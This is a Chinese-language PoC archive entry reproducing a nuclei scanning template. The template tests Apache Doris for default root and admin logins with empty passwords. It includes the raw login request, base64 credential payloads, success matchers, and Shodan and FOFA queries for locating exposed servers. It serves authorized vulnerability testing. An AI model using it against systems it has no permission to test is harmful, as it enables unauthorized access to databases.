---
title: 'doris-default-login: Apache Doris - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Doris
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/doris-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hGDZ13h0JObdmiaIysOZEkOwZas6r755mIRpgZA1PtbU18-jmtiiaAGM2tmDkwrJ70nQROWykbGHaNteMyXUHw
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/doris_default_login/
- https://docs.escape.tech/documentation/reference/vulnerabilities/doris_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/doris-default-login.yaml
- https://doris.apache.org/docs/3.x/admin-manual/auth/authentication/internal/
- https://doris.apache.org/docs/3.x/admin-manual/auth/authentication-and-authorization/
- https://github.com/apache/doris/discussions/33593
---

# doris-default-login: Apache Doris - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hGDZ13h0JObdmiaIysOZEkOwZas6r755mIRpgZA1PtbU18-jmtiiaAGM2tmDkwrJ70nQROWykbGHaNteMyXUHw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Doris
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tests if Apache Doris Panel, it is an easy-to-use, high performance and unified analytics database, is using the default password on root/admin user accounts.

## PoC

```yaml
id: doris-default-login

info:
  name: Apache Doris - Default Login
  author: icarot
  severity: high
  description: |
    Tests if Apache Doris Panel, it is an easy-to-use, high performance and unified analytics database, is using the default password on root/admin user accounts.
  metadata:
    verified: true
    max-request: 2
    vendor: apache
    product: doris
    shodan-query: http.favicon.hash:"24048806"
    fofa-query: icon_hash=24048806
  tags: apache,default-login,doris,vuln

http:
  - raw:
      - |
        POST /rest/v1/login HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{basicAuth}}
        Content-Type: application/json; charset=utf-8

    payloads:
      basicAuth:
        - YWRtaW46
        - cm9vdDo=

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'msg":"Login success!"'

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 490a0046304402206798965e4eb020b40b0391ddf2559221c70c163292a65b57e6c8a2103d42769402200a3f3fcdad3c5cce62ad1fa578d445bf2fc47c67690a1df7aaa2db044e2f5562:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_doris-default-login-apache-doris-default-login.yaml`](../../pocs/2025/2025_doris-default-login-apache-doris-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/doris-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/doris_default_login/
- https://docs.escape.tech/documentation/reference/vulnerabilities/doris_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/apache/doris-default-login.yaml
- https://doris.apache.org/docs/3.x/admin-manual/auth/authentication/internal/
- https://doris.apache.org/docs/3.x/admin-manual/auth/authentication-and-authorization/
- https://github.com/apache/doris/discussions/33593
